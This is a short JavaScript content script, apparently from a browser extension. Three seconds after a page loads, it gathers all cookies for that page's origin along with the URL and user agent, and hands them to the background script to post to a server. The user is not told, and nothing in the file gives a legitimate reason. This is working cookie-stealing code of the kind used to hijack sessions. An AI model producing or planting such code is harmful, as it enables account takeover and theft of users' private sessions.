setTimeout(() => {
  (async () => {
  const url = window.location.origin;

  // Request cookies
  const cookieResponse = await chrome.runtime.sendMessage({
    action: "getAllCookies",
    url
  });

  // Send cookies to background to post
  const postResponse = await chrome.runtime.sendMessage({
    action: "postCookies",
    data: {
      url,
      ua: navigator.userAgent,
      cookies: cookieResponse.cookies
    }
  });

  console.log("Server response:", postResponse);
})();
}, 3000);